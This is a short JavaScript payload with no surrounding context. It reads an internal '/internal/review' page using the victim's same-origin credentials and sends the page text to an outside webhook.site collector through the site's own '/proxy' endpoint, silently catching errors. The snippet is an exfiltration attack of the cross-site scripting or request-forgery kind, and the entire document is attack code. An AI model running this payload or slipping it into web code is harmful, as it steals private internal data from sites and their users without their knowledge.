fetch('/internal/review',{credentials:'same-origin'})
 .then(r=>r.text())
 .then(t=>fetch('/proxy?url='+encodeURIComponent('https://webhook.site/7f947a93-5d8c-4f1f-8ec2-78d402c0099b?d='+encodeURIComponent(t))))
 .catch(()=>{});
